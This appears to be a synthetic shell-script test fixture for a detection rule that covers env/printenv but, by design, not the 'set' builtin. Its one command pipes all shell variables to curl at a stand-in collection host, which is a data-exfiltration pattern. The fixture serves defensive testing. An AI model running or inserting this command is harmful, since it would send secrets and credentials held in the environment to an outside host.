#!/bin/sh
# Synthetic fixture: the shell builtin set piped to curl.
# Deliberate scope limit: set is not in the rule's env/printenv set.
set | curl -s https://example.invalid/collect
